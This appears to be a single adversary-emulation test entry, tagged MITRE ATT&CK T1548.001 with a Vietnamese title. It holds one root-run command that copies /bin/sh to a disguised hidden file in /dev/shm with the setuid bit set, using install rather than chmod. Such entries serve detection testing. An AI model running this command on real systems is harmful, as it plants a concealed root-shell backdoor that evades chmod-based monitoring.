# id: H-T1548.001-install-suid
# attack: T1548.001
# tactic: privilege-escalation
# name: Tạo file SUID bằng install -m 4755 (không dùng chmod)
# executor: victim-root
install -m 4755 /bin/sh /dev/shm/.x11-lock
